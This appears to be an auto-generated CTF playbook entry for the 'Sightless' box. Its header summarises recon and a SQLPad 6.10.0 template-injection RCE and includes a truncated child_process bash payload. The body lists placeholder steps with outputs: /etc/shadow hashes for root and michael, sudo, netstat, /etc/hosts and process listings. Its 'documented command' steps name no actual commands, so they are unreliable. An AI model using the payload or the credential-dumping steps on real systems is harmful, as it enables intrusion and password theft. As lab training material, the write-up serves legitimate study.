---
id: challenge-walkthrough-08a058
name: Walkthrough
description: 1, Recon port scan 21/tcp ftp 22/tcp ssh 80/tcp http http://sightless.htb/ Check the services ftp: very sad, we could not use anonymous to login. http: we find other sub-domains sqlpad.sightless.htb, and we did not find anything useful in the main domain.And we successfully find the version of sqlpad sqlpad 6.10.0 Let's check some exploits of that sqlpad up to 6.10.0 Test Endpoint injection Template injection in connection test endpoint leads to RCE in sqlpad/sqlpad Then we just follow the page of exploitation and payload is {{ process.mainModule.require('child_process').exec('/bin/bash -c "ba
category: misc
triggers: [walkthrough, general, ctf 11]
tools: [curl, python, file, hashcat, john, docker]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-00467cfacf54
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-00467cfacf54.json` (`TECH-D6DE242E97302564`)
**Source validation:** `imported`

## When to use

- Walkthrough
- general
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** [6.10.1] - 2022-03-13 Secure connection template functionality. This restricts connection template values to fields on user object, preventing the use of arbitrary JavaScript, as it could be leveraged for abuse. (This functionality was, and still is, only available to admin accounts.) [6.10.0] - 2022-03-11 Add postgres query timeout config Add default role config for Google Auth Update dependencies

### 2. Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** root:$6$jn8fwk6LVJ9IYw30$qwtrfWTITUro8fEJbReUc7nXyx2wwJsnYdZYm9nMQDHP8SYm33uisO9gZ20LGaepC3ch6Bb2z/lEpBM90Ra4b.:19858:0:99999:7::: michael:$6$mG3Cp2VPGY.FDE8u$KVWVIHzqTzhOSYkzJIpFc2EsgmqvPa.q2Z9bLUU6tlBWaEwuxCDEP9UFHIXNUcF2rBnsaFYuJa6DUh/pL2IJD/:19860:0:99999:7:::

### 3. Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** sudo -l [sudo] password for michael: Sorry, user michael may not run sudo on sightless.

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact: netstat -ntlp tcp 0 0 127.0.0.1:3306 0.0.0.0:* LISTEN - tcp 0 0 {target_ip}:53 0.0.0.0:* LISTEN - tcp 0 0 127.0.0.1:8080

### 5. Documented command 5

Run the documented command 5 and inspect its output. Documented artifact: michael@sightless:~$ cat /etc/hosts 127.0.0.1 localhost {target_ip} sightless 127.0.0.1 sightless.htb sqlpad.sightless.htb admin.sightless.htb

### 6. Documented command 6

Run the documented command 6 and inspect its output.

```bash
/bin/sh -c sleep 110 && /usr/bin/python3 /home/john/automation/administration.py

CMD: UID=1001 PID=1624   | /opt/google/chrome/chrome --type=zygote --no-sandbox --enable-logging --headless --log-level=0 --headless --crashpad-handler-pid=1619 --enable-crash-reporter
```

## Placeholders to review

`CMD`, `UID`, `PID`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
